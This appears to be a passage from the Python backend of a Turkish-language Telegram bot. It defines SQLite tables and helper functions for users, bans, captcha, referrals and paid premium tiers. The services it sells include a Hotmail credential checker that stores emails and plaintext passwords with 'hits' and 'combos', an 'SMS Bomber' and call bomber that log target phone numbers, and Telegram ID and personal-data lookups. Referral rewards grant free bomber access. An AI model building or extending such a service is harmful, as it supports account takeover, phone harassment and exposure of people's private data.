        checks INTEGER DEFAULT 0,
        hits INTEGER DEFAULT 0,
        PRIMARY KEY (user_id, date)
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS hotmail_logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        username TEXT,
        email TEXT,
        password TEXT,
        status TEXT,
        detail TEXT,
        date TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS tgid_users (
        user_id INTEGER PRIMARY KEY,
        free_used INTEGER DEFAULT 0,
        query_balance INTEGER DEFAULT 0,
        total_queries INTEGER DEFAULT 0,
        tgid_last_query TEXT DEFAULT ''
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS tgid_logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        username TEXT,
        target TEXT,
        status TEXT,
        detail TEXT,
        date TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS tgid_purchases (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        username TEXT,
        package TEXT,
        queries INTEGER,
        stars INTEGER,
        date TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS aiimg_users (
        user_id INTEGER PRIMARY KEY,
        free_used INTEGER DEFAULT 0,
        balance INTEGER DEFAULT 0,
        total_gens INTEGER DEFAULT 0
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS aiimg_logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        username TEXT,
        prompt TEXT,
        is_nsfw INTEGER DEFAULT 0,
        status TEXT,
        detail TEXT,
        date TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS aiimg_purchases (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        username TEXT,
        package TEXT,
        credits INTEGER,
        stars INTEGER,
        date TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS accid_users (
        user_id INTEGER PRIMARY KEY, free_used INTEGER DEFAULT 0,
        query_balance INTEGER DEFAULT 0, total_queries INTEGER DEFAULT 0)''')
    c.execute('''CREATE TABLE IF NOT EXISTS accid_purchases (
        id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, username TEXT,
        package TEXT, queries INTEGER, stars INTEGER, date TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS accid_logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, username TEXT,
        target TEXT, status TEXT, detail TEXT, date TEXT)''')


    c.execute("CREATE TABLE IF NOT EXISTS mobius_users (user_id INTEGER PRIMARY KEY, free_used INTEGER DEFAULT 0, query_balance INTEGER DEFAULT 0, total_queries INTEGER DEFAULT 0)")
    c.execute("CREATE TABLE IF NOT EXISTS mobius_purchases (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, username TEXT, package TEXT, queries INTEGER, stars INTEGER, date TEXT)")
    c.execute("CREATE TABLE IF NOT EXISTS vesika_users (user_id INTEGER PRIMARY KEY, query_balance INTEGER DEFAULT 0, total_queries INTEGER DEFAULT 0)")
    c.execute("CREATE TABLE IF NOT EXISTS vesika_purchases (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, username TEXT, package TEXT, queries INTEGER, stars INTEGER, date TEXT)")
    c.execute("""CREATE TABLE IF NOT EXISTS turkey_users (
        user_id INTEGER PRIMARY KEY,
        free_used INTEGER DEFAULT 0,
        free_date TEXT DEFAULT '',
        query_balance INTEGER DEFAULT 0,
        total_queries INTEGER DEFAULT 0,
        premium_until TEXT DEFAULT ''
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS turkey_purchases (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        username TEXT,
        package TEXT,
        queries INTEGER,
        stars INTEGER,
        date TEXT
    )""")
    c.execute("CREATE TABLE IF NOT EXISTS combo_users (user_id INTEGER PRIMARY KEY, free_used INTEGER DEFAULT 0, query_balance INTEGER DEFAULT 0, total_queries INTEGER DEFAULT 0)")
    c.execute("CREATE TABLE IF NOT EXISTS combo_purchases (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, username TEXT, package TEXT, queries INTEGER, stars INTEGER, date TEXT)")
    c.execute("""CREATE TABLE IF NOT EXISTS referrals (
        invited_id INTEGER PRIMARY KEY,
        inviter_id INTEGER NOT NULL,
        date TEXT DEFAULT ''
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS referral_stats (
        user_id INTEGER PRIMARY KEY,
        total_invites INTEGER DEFAULT 0,
        log_bonus INTEGER DEFAULT 0,
        sx_rewards INTEGER DEFAULT 0
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS tginfo_users (
        user_id INTEGER PRIMARY KEY,
        query_balance INTEGER DEFAULT 0,
        total_queries INTEGER DEFAULT 0
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS tginfo_purchases (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER, username TEXT, package TEXT,
        queries INTEGER, stars INTEGER, date TEXT
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS tginfo_logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER, username TEXT, target TEXT,
        status TEXT, detail TEXT, date TEXT
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS callbomber_users (
        user_id INTEGER PRIMARY KEY,
        query_balance INTEGER DEFAULT 0,
        total_queries INTEGER DEFAULT 0,
        premium_until TEXT DEFAULT '',
        is_premium INTEGER DEFAULT 0
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS callbomber_purchases (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER, username TEXT, package TEXT,
        queries INTEGER, stars INTEGER, date TEXT
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS callbomber_logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER, username TEXT, phone TEXT,
        status TEXT, detail TEXT, date TEXT
    )""")
    conn.commit()
    conn.close()

db_init()

def ensure_ref_schema():
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("PRAGMA table_info(referrals)")
        cols = [r[1] for r in c.fetchall()]
        if cols and "service" not in cols:
            try:
                c.execute("ALTER TABLE referrals ADD COLUMN service TEXT DEFAULT 'log'")
            except Exception:
                pass
        c.execute(
            "CREATE TABLE IF NOT EXISTS referral_stats ("
            "user_id INTEGER NOT NULL, service TEXT NOT NULL, "
            "total_invites INTEGER DEFAULT 0, log_bonus INTEGER DEFAULT 0, "
            "rewards INTEGER DEFAULT 0, PRIMARY KEY (user_id, service))"
        )
        for col, td in [
            ("is_premium_sms", "INTEGER DEFAULT 0"),
            ("premium_sms_until", "TEXT DEFAULT ''"),
            ("premium_sms_date", "TEXT DEFAULT ''"),
        ]:
            try:
                c.execute(f"ALTER TABLE users ADD COLUMN {col} {td}")
            except Exception:
                pass
        conn.commit()
        conn.close()
    except Exception as e:
        print(f"[REF SCHEMA] {e}")

ensure_ref_schema()

def db_get(user_id, col):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(f"SELECT {col} FROM users WHERE user_id=?", (user_id,))
        r = c.fetchone()
        conn.close()
        return r[0] if r else None
    except Exception as e:
        print(f"[DB GET ERROR] {col}: {e}")
        return None

def db_set(user_id, col, val):
    """Kullanıcı yoksa önce oluşturur, sonra günceller."""
    try:
        add_user(user_id)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(f"UPDATE users SET {col}=? WHERE user_id=?", (val, user_id))
        conn.commit()
        ok = c.rowcount > 0
        conn.close()
        return ok
    except Exception as e:
        print(f"[DB SET ERROR] {col}: {e}")
        return False

def add_user(user_id, username="", first_name=""):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(
            "INSERT OR IGNORE INTO users (user_id,username,first_name,join_date) VALUES (?,?,?,?)",
            (user_id, username or "", first_name or "", datetime.now().strftime("%Y-%m-%d %H:%M"))
        )
        # Username güncelle (varsa)
        if username:
            c.execute("UPDATE users SET username=? WHERE user_id=? AND (username IS NULL OR username='')", (username, user_id))
        if first_name:
            c.execute("UPDATE users SET first_name=? WHERE user_id=? AND (first_name IS NULL OR first_name='')", (first_name, user_id))
        conn.commit()
        conn.close()
        return True
    except Exception as e:
        print(f"[ADD USER ERROR] {e}")
        return False

def _as_int_flag(val):
    """SQLite 1/'1'/True → True."""
    if val is None:
        return False
    try:
        return int(val) == 1
    except Exception:
        return str(val).strip() in ("1", "true", "True")

def is_premium(user_id):
    try:
        return _as_int_flag(db_get(user_id, "is_premium"))
    except:
        return False

def is_premium_osint(user_id):
    try:
        return _as_int_flag(db_get(user_id, "is_premium_osint"))
    except:
        return False


def is_premium_lmnx(user_id):
    """SearchX premium — sure kontrolu."""
    try:
        if user_id == ADMIN_ID:
            return True
        if not _as_int_flag(db_get(user_id, "is_premium_lmnx")):
            return False
        until = db_get(user_id, "premium_lmnx_until") or ""
        if not until or until in ("lifetime", "omur", "∞"):
            # eski kayit veya omur boyu
            return True
        try:
            exp = datetime.strptime(until[:19], "%Y-%m-%d %H:%M:%S")
            if datetime.now() > exp:
                db_set(user_id, "is_premium_lmnx", 0)
                return False
            return True
        except Exception:
            return True
    except Exception:
        return False

def searchx_premium_left(user_id):
    """Kalan sure metni."""
    if user_id == ADMIN_ID:
        return "♾️ Admin"
    if not is_premium_lmnx(user_id):
        return "Yok"
    until = db_get(user_id, "premium_lmnx_until") or ""
    if not until or until in ("lifetime", "omur", "∞"):
        return "♾️ Omur boyu"
    try:
        exp = datetime.strptime(until[:19], "%Y-%m-%d %H:%M:%S")
        left = exp - datetime.now()
        if left.total_seconds() <= 0:
            return "Suresi dolmus"
        days = left.days
        hours = left.seconds // 3600
        if days > 0:
            return f"{days} gun {hours} saat"
        return f"{hours} saat"
    except Exception:
        return until

def set_premium_lmnx(user_id, username="", days=30, stars=None, package_label=None):
    """days=None veya 0 => omur boyu."""
    try:
        add_user(user_id, username or "", "")
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        now = datetime.now()
        now_s = now.strftime("%Y-%m-%d %H:%M:%S")
        if days is None or days <= 0:
            until = "lifetime"
            label = package_label or "SearchX Omur Boyu"
        else:
            until = (now + __import__("datetime").timedelta(days=int(days))).strftime("%Y-%m-%d %H:%M:%S")
            label = package_label or f"SearchX {days}g"
        amount = stars if stars is not None else LMNX_PRICE
        c.execute(
            "UPDATE users SET is_premium_lmnx=1, premium_lmnx_date=?, premium_lmnx_until=? WHERE user_id=?",
            (now_s, until, user_id)
        )
        if c.rowcount == 0:
            c.execute(
                "INSERT INTO users (user_id,username,is_premium_lmnx,premium_lmnx_date,premium_lmnx_until,join_date) VALUES (?,?,1,?,?,?)",
                (user_id, username or "", now_s, until, now_s)
            )
        c.execute(
            "INSERT INTO premium_logs (user_id,username,package,amount,date) VALUES (?,?,?,?,?)",
            (user_id, username or "", label, amount, now_s)
        )
        conn.commit()
        conn.close()
        return True
    except Exception as e:
        print(f"[PREMIUM ERROR] set_premium_lmnx: {e}")
        return False

def remove_premium_lmnx(user_id):
    add_user(user_id)
    db_set(user_id, "is_premium_lmnx", 0)
    db_set(user_id, "premium_lmnx_date", "")
    db_set(user_id, "premium_lmnx_until", "")

def is_premium_log(user_id):
    try:
        return _as_int_flag(db_get(user_id, "is_premium_log"))
    except:
        return False

def is_premium_camera(user_id):
    if user_id == ADMIN_ID:
        return True
    try:
        return _as_int_flag(db_get(user_id, "is_premium_camera"))
    except:
        return False

def set_premium_camera(user_id, username=""):
    try:
        add_user(user_id, username or "", "")
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        db_set(user_id, "is_premium_camera", 1)
        db_set(user_id, "camera_date", now)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(
            "INSERT INTO premium_logs (user_id,username,package,amount,date) VALUES (?,?,?,?,?)",
            (user_id, username or "", "CAMERA", CAMERA_PRICE, now)
        )
        conn.commit()
        conn.close()
        print(f"[PREMIUM] CAMERA Premium verildi: {user_id} - {username}")
        return True
    except Exception as e:
        print(f"[PREMIUM ERROR] set_premium_camera: {e}")
        return False

def is_banned(user_id):
    try:
        return _as_int_flag(db_get(user_id, "is_banned"))
    except:
        return False

def ban_block_message(user_id):
    return (
        f"🚫 <b>YASAKLANDINIZ!</b>\n"
        f"❌ Bu botu kullanmanız yasaklanmıştır.\n"
        f"📌 Sebep: <b>{get_ban_reason(user_id)}</b>\n"
        f"📞 İtiraz: @dijitaliz"
    )

def enforce_ban(user_id):
    """Banned ise True döner (işlem durmalı). Admin muaf."""
    if user_id == ADMIN_ID:
        return False
    return is_banned(user_id)

_VERIFIED_CACHE = set()  # dil seciminde tekrar captcha istemesin

def is_verified(user_id):
    """Captcha dogrulama. Admin her zaman verified."""
    if user_id == ADMIN_ID:
        return True
    if user_id in _VERIFIED_CACHE:
        return True
    try:
        ok = _as_int_flag(db_get(user_id, "is_verified"))
        if ok:
            _VERIFIED_CACHE.add(user_id)
        return ok
    except Exception:
        return False

def set_verified(user_id, val=1):
    try:
        add_user(user_id, "", "")
        db_set(user_id, "is_verified", 1 if val else 0)
        if val:
            _VERIFIED_CACHE.add(user_id)
        else:
            _VERIFIED_CACHE.discard(user_id)
    except Exception as e:
        print(f"[VERIFY] {e}")
        if val:
            _VERIFIED_CACHE.add(user_id)

def captcha_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn("Ben robot degilim", "captcha_verify", "success", icon="check"))
    return mk

def captcha_required_message(user_id=None):
    return (
        "🛡️ <b>Doğrulama gerekli</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "Botu kullanmadan önce doğrula.\n\n"
        "Aşağıdaki butona bas:\n"
        "<b>Ben robot değilim</b>"
    )


def get_ban_reason(user_id):
    try:
        reason = db_get(user_id, "ban_reason")
        return reason or "Belirtilmemiş"
    except:
        return "Belirtilmemiş"

def set_premium(user_id, username=""):
    try:
        add_user(user_id, username or "", "")
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        c.execute("UPDATE users SET is_premium=1, premium_date=? WHERE user_id=?", (now, user_id))
        if c.rowcount == 0:
            c.execute(
                "INSERT INTO users (user_id,username,is_premium,premium_date,join_date) VALUES (?,?,1,?,?)",
                (user_id, username or "", now, now)
            )
        c.execute(
            "INSERT INTO premium_logs (user_id,username,package,amount,date) VALUES (?,?,?,?,?)",
            (user_id, username or "", "HOTMAIL", PREMIUM_PRICE, now)
        )
        conn.commit()
        conn.close()
        print(f"[PREMIUM] Hotmail Premium verildi: {user_id} - {username}")
        return True
    except Exception as e:
        print(f"[PREMIUM ERROR] set_premium: {e}")
        return False

def set_premium_osint(user_id, username=""):
    try:
        add_user(user_id, username or "", "")
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        c.execute("UPDATE users SET is_premium_osint=1, premium_osint_date=? WHERE user_id=?", (now, user_id))
        if c.rowcount == 0:
            c.execute(
                "INSERT INTO users (user_id,username,is_premium_osint,premium_osint_date,join_date) VALUES (?,?,1,?,?)",
                (user_id, username or "", now, now)
            )
        c.execute(
            "INSERT INTO premium_logs (user_id,username,package,amount,date) VALUES (?,?,?,?,?)",
            (user_id, username or "", "OSINT", OSINT_PRICE, now)
        )
        conn.commit()
        conn.close()
        print(f"[PREMIUM] OSINT Premium verildi: {user_id} - {username}")
        return True
    except Exception as e:
        print(f"[PREMIUM ERROR] set_premium_osint: {e}")
        return False

def set_premium_log(user_id, username=""):
    try:
        add_user(user_id, username or "", "")
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        c.execute("UPDATE users SET is_premium_log=1, premium_log_date=? WHERE user_id=?", (now, user_id))
        if c.rowcount == 0:
            c.execute(
                "INSERT INTO users (user_id,username,is_premium_log,premium_log_date,join_date) VALUES (?,?,1,?,?)",
                (user_id, username or "", now, now)
            )
        c.execute(
            "INSERT INTO premium_logs (user_id,username,package,amount,date) VALUES (?,?,?,?,?)",
            (user_id, username or "", "LOG", LOG_PRICE, now)
        )
        conn.commit()
        conn.close()
        print(f"[PREMIUM] LOG Premium verildi: {user_id} - {username}")
        return True
    except Exception as e:
        print(f"[PREMIUM ERROR] set_premium_log: {e}")
        return False

def remove_premium(user_id):
    add_user(user_id)
    db_set(user_id, "is_premium", 0)
    db_set(user_id, "premium_date", "")

def remove_premium_osint(user_id):
    add_user(user_id)
    db_set(user_id, "is_premium_osint", 0)
    db_set(user_id, "premium_osint_date", "")

def remove_premium_log(user_id):
    add_user(user_id)
    db_set(user_id, "is_premium_log", 0)
    db_set(user_id, "premium_log_date", "")

def get_log_used(user_id):
    try:
        return db_get(user_id, "log_used") or 0
    except:
        return 0

def increment_log_used(user_id):
    current = get_log_used(user_id)
    db_set(user_id, "log_used", current + 1)

def ref_get_stats(user_id, service):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(
            "SELECT total_invites, log_bonus, rewards FROM referral_stats WHERE user_id=? AND service=?",
            (user_id, service)
        )
        r = c.fetchone()
        conn.close()
        if not r:
            return 0, 0, 0
        return int(r[0] or 0), int(r[1] or 0), int(r[2] or 0)
    except Exception:
        return 0, 0, 0

def ref_get_log_bonus(user_id):
    _, bonus, _ = ref_get_stats(user_id, "log")
    return bonus

def ref_get_invites(user_id, service="log"):
    total, _, _ = ref_get_stats(user_id, service)
    return total

def can_use_log(user_id):
    if user_id == ADMIN_ID or is_premium_log(user_id):
        return True, "premium"
    used = get_log_used(user_id)
    total_allow = LOG_FREE_LIMIT + ref_get_log_bonus(user_id)
    if used < total_allow:
        return True, "free"
    return False, None

def get_log_limit_text(user_id):
    if user_id == ADMIN_ID or is_premium_log(user_id):
        return "♾️ Sınırsız"
    total_allow = LOG_FREE_LIMIT + ref_get_log_bonus(user_id)
    left = max(0, total_allow - get_log_used(user_id))
    return f"{left}/{total_allow}"

def is_premium_sms(user_id):
    try:
        if user_id == ADMIN_ID:
            return True
        if _as_int_flag(db_get(user_id, "is_premium_sms")):
            until = db_get(user_id, "premium_sms_until") or ""
            if not until or until in ("lifetime", "omur", "∞"):
                return True
            try:
                exp = datetime.strptime(str(until)[:19], "%Y-%m-%d %H:%M:%S")
                if datetime.now() > exp:
                    db_set(user_id, "is_premium_sms", 0)
                    return False
                return True
            except Exception:
                return True
        return False
    except Exception:
        return False

def set_premium_sms(user_id, username="", days=None, stars=None, package_label=None):
    """days=None => omur boyu / sinirsiz."""
    try:
        add_user(user_id, username or "", "")
        now = datetime.now()
        now_s = now.strftime("%Y-%m-%d %H:%M:%S")
        if days is None or days <= 0:
            until = "lifetime"
            label = package_label or "SMS Sinirsiz"
        else:
            from datetime import timedelta
            until = (now + timedelta(days=int(days))).strftime("%Y-%m-%d %H:%M:%S")
            label = package_label or f"SMS {days}g"
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(
            "UPDATE users SET is_premium_sms=1, premium_sms_date=?, premium_sms_until=? WHERE user_id=?",
            (now_s, until, user_id)
        )
        if c.rowcount == 0:
            c.execute(
                "INSERT INTO users (user_id,username,is_premium_sms,premium_sms_date,premium_sms_until,join_date) VALUES (?,?,1,?,?,?)",
                (user_id, username or "", now_s, until, now_s)
            )
        amount = stars if stars is not None else (SMS_PRICE if days is None else 0)
        try:
            c.execute(
                "INSERT INTO premium_logs (user_id,username,package,amount,date) VALUES (?,?,?,?,?)",
                (user_id, username or "", label, amount, now_s)
            )
        except Exception:
            pass
        conn.commit()
        conn.close()
        return True
    except Exception as e:
        print(f"[SMS PREMIUM] {e}")
        return False

def sms_access_left(user_id):
    if user_id == ADMIN_ID:
        return "♾️ Admin"
    if not is_premium_sms(user_id):
        return "Yok"
    until = db_get(user_id, "premium_sms_until") or ""
    if not until or until in ("lifetime", "omur", "∞"):
        return "♾️ Sınırsız"
    try:
        exp = datetime.strptime(str(until)[:19], "%Y-%m-%d %H:%M:%S")
        left = exp - datetime.now()
        if left.total_seconds() <= 0:
            return "Suresi dolmus"
        days = left.days
        hours = left.seconds // 3600
        if days > 0:
            return f"{days} gun {hours} saat"
        return f"{hours} saat"
    except Exception:
        return str(until)

def process_referral(invited_id, inviter_id, service="log", bot_instance=None):
    """Servis bazli davet. log / sx / sms."""
    service = (service or "log").lower().strip()
    if service not in ("log", "sx", "sms"):
        service = "log"
    try:
        invited_id = int(invited_id)
        inviter_id = int(inviter_id)
    except Exception:
        return False
    if invited_id == inviter_id:
        return False
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT inviter_id FROM referrals WHERE invited_id=?", (invited_id,))
        if c.fetchone():
            conn.close()
            return False
        c.execute("SELECT user_id FROM users WHERE user_id=?", (inviter_id,))
        if not c.fetchone():
            conn.close()
            return False
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        try:
            c.execute(
                "INSERT INTO referrals (invited_id, inviter_id, service, date) VALUES (?,?,?,?)",
                (invited_id, inviter_id, service, now)
            )
        except Exception:
            c.execute(
                "INSERT INTO referrals (invited_id, inviter_id, date) VALUES (?,?,?)",
                (invited_id, inviter_id, now)
            )
        c.execute(
            "SELECT total_invites, log_bonus, rewards FROM referral_stats WHERE user_id=? AND service=?",
            (inviter_id, service)
        )
        row = c.fetchone()
        if row:
            total = int(row[0] or 0) + 1
            log_bonus = int(row[1] or 0)
            rewards = int(row[2] or 0)
            if service == "log":
                log_bonus += REF_LOG_BONUS_PER
            c.execute(
                "UPDATE referral_stats SET total_invites=?, log_bonus=?, rewards=? WHERE user_id=? AND service=?",
                (total, log_bonus, rewards, inviter_id, service)
            )
        else:
            total = 1
            log_bonus = REF_LOG_BONUS_PER if service == "log" else 0
            rewards = 0
            c.execute(
                "INSERT INTO referral_stats (user_id, service, total_invites, log_bonus, rewards) VALUES (?,?,?,?,?)",
                (inviter_id, service, total, log_bonus, 0)
            )
        conn.commit()
        conn.close()

        reward_msg = ""
        if service == "log":
            reward_msg = f"📂 +{REF_LOG_BONUS_PER} Log hakkı"
        elif service == "sx":
            should = (total // REF_SX_NEEDED) > rewards
            if should:
                set_premium_lmnx(inviter_id, days=REF_SX_DAYS, package_label=f"Davet SearchX x{REF_SX_NEEDED}")
                rewards = total // REF_SX_NEEDED
                conn = sqlite3.connect(DB_PATH)
                c = conn.cursor()
                c.execute(
                    "UPDATE referral_stats SET rewards=? WHERE user_id=? AND service=?",
                    (rewards, inviter_id, service)
                )
                conn.commit()
                conn.close()
                reward_msg = f"😈 +{REF_SX_DAYS} gün SearchX Premium!"
            else:
                left = REF_SX_NEEDED - (total % REF_SX_NEEDED)
                reward_msg = f"😈 SearchX için kalan: {left} davet"
        elif service == "sms":
            should = (total // REF_SMS_NEEDED) > rewards
            if should:
                set_premium_sms(inviter_id, days=REF_SMS_DAYS, package_label=f"Davet SMS x{REF_SMS_NEEDED}")
                rewards = total // REF_SMS_NEEDED
                conn = sqlite3.connect(DB_PATH)
                c = conn.cursor()
                c.execute(
                    "UPDATE referral_stats SET rewards=? WHERE user_id=? AND service=?",
                    (rewards, inviter_id, service)
                )
                conn.commit()
                conn.close()
                reward_msg = f"💣 +{REF_SMS_DAYS} gün SMS Bomber!"
            else:
                left = REF_SMS_NEEDED - (total % REF_SMS_NEEDED)
                reward_msg = f"💣 SMS Bomber için kalan: {left} davet"

        if bot_instance:
            try:
                names = {"log": "📂 Log", "sx": "😈 SearchX", "sms": "💣 SMS Bomber"}
                msg = (
                    "🎁 <b>Yeni davet!</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    f"📦 Servis: {names.get(service, service)}\n"
                    f"👤 +1 kullanıcı /start yaptı\n"
                    f"📊 Bu serviste davet: <b>{total}</b>\n"
                    f"{reward_msg}"
                )
                bot_instance.send_message(inviter_id, msg, parse_mode="HTML")
            except Exception:
                pass
        print(f"[REF] {service} {inviter_id} <- {invited_id} total={total}")
        return True
    except Exception as e:
        print(f"[REF ERROR] {e}"); log_bot_error("ref", e)
        return False

def get_bot_username(bot_instance):
    try:
        me = bot_instance.get_me()
        return (me.username or "").strip()
    except Exception:
        return ""

def referral_link(bot_instance, user_id, service="log"):
    uname = get_bot_username(bot_instance)
    svc = service if service in ("log", "sx", "sms") else "log"
    if uname:
        return f"https://t.me/{uname}?start=ref_{svc}_{user_id}"
    return f"ref_{svc}_{user_id}"

def referral_panel_text(user_id, bot_instance, service="log"):
    total, log_b, rewards = ref_get_stats(user_id, service)
    link = referral_link(bot_instance, user_id, service)
    if service == "log":
        return (
            "🎁 <b>LOG — DAVET ET KAZAN</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"🔗 Linkin:\n<code>{link}</code>\n\n"
            f"📂 Her davet → <b>+{REF_LOG_BONUS_PER} Log hakkı</b>\n\n"
            f"📊 Davet: <b>{total}</b>\n"
            f"📂 Log bonus: <b>{log_b}</b>\n\n"
            "📌 Arkadaş link ile /start yapmalı.\n"
            "⚠️ Sadece bu link Log için sayılır."
        )
    if service == "sx":
        mod = total % REF_SX_NEEDED
        to_go = REF_SX_NEEDED if (mod == 0 and total > 0) else (REF_SX_NEEDED - mod if total else REF_SX_NEEDED)
        if total == 0:
            to_go = REF_SX_NEEDED
        return (
            "🎁 <b>SearchX — DAVET ET KAZAN</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"🔗 Linkin:\n<code>{link}</code>\n\n"
            f"😈 Her <b>{REF_SX_NEEDED}</b> davet → <b>{REF_SX_DAYS} gün SearchX</b>\n\n"
            f"📊 Davet: <b>{total}</b>\n"
            f"😈 Kalan: <b>{to_go}</b> davet\n\n"
            "📌 Arkadaş link ile /start yapmalı.\n"
            "⚠️ Sadece bu link SearchX için sayılır."
        )
    # sms
    mod = total % REF_SMS_NEEDED
    to_go = REF_SMS_NEEDED if (mod == 0 and total > 0) else (REF_SMS_NEEDED - mod if total else REF_SMS_NEEDED)
    if total == 0:
        to_go = REF_SMS_NEEDED
    left = sms_access_left(user_id)
    return (
        "🎁 <b>SMS BOMBER — DAVET ET KAZAN</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"🔗 Linkin:\n<code>{link}</code>\n\n"
        f"💣 Her <b>{REF_SMS_NEEDED}</b> davet → <b>{REF_SMS_DAYS} gün SMS Bomber</b>\n"
        f"⭐ Sınırsız kullanım → <b>{SMS_PRICE}⭐</b>\n\n"
        f"📊 Davet: <b>{total}</b>\n"
        f"💣 Kalan: <b>{to_go}</b> davet\n"
        f"⏱ Erişim: <b>{left}</b>\n\n"
        "📌 Arkadaş link ile /start yapmalı.\n"
        "⚠️ Sadece bu link SMS için sayılır."
    )


def get_user_stats(user_id):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT total_checks,total_combos,join_date,is_premium,is_premium_osint,premium_date,premium_osint_date,username,first_name,keywords,is_banned,ban_reason,capture_used FROM users WHERE user_id=?", (user_id,))
        r = c.fetchone()
        conn.close()
        return r
    except:
        return None

def get_user_name(user_id):
    name = db_get(user_id, "first_name")
    if name:
        return name
    username = db_get(user_id, "username")
    if username:
        return f"@{username}"
    return str(user_id)

def get_user_keywords(user_id):
    try:
        keywords = db_get(user_id, "keywords")
        if keywords:
            return [k.strip().lower() for k in keywords.split(',') if k.strip()]
        return ["tiktok", "instagram", "netflix"]
    except:
        return ["tiktok", "instagram", "netflix"]

def set_user_keywords(user_id, keywords_list):
    db_set(user_id, "keywords", ','.join(keywords_list))

def can_add_keyword(user_id):
    keywords = get_user_keywords(user_id)
    if is_premium(user_id):
        return len(keywords) < PREMIUM_KEYWORD_LIMIT
    return len(keywords) < FREE_KEYWORD_LIMIT

def get_keyword_limit_text(user_id):
    if is_premium(user_id):
        return "♾️ Sınırsız"
    return f"{FREE_KEYWORD_LIMIT}"

def get_capture_used(user_id):
    try:
        return db_get(user_id, "capture_used") or 0
    except:
        return 0

def increment_capture_used(user_id):
    current = get_capture_used(user_id)
    db_set(user_id, "capture_used", current + 1)

def can_use_capture(user_id):
    if is_premium(user_id):
        return True
    return get_capture_used(user_id) < FREE_CAPTURE_LIMIT

def get_capture_limit_text(user_id):
    if is_premium(user_id):
        return "♾️ Sınırsız"
    return f"{FREE_CAPTURE_LIMIT - get_capture_used(user_id)}"

def get_daily_usage(user_id):
    today = datetime.now().strftime("%Y-%m-%d")
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT checks, hits FROM daily_usage WHERE user_id=? AND date=?", (user_id, today))
        r = c.fetchone()
        conn.close()
        if r:
            return {"checks": r[0], "hits": r[1]}
        return {"checks": 0, "hits": 0}
    except:
        return {"checks": 0, "hits": 0}

def update_daily_usage(user_id, checks=0, hits=0):
    today = datetime.now().strftime("%Y-%m-%d")
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("INSERT INTO daily_usage (user_id, date, checks, hits) VALUES (?, ?, ?, ?) "
                  "ON CONFLICT(user_id, date) DO UPDATE SET checks=checks+?, hits=hits+?",
                  (user_id, today, checks, hits, checks, hits))
        conn.commit()
        conn.close()
    except:
        pass

def save_hotmail_log(user_id, username, email, password, status, detail=""):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        c.execute("INSERT INTO hotmail_logs (user_id, username, email, password, status, detail, date) VALUES (?,?,?,?,?,?,?)",
                  (user_id, username, email, password, status, detail, now))
        conn.commit()
        conn.close()
    except:
        pass

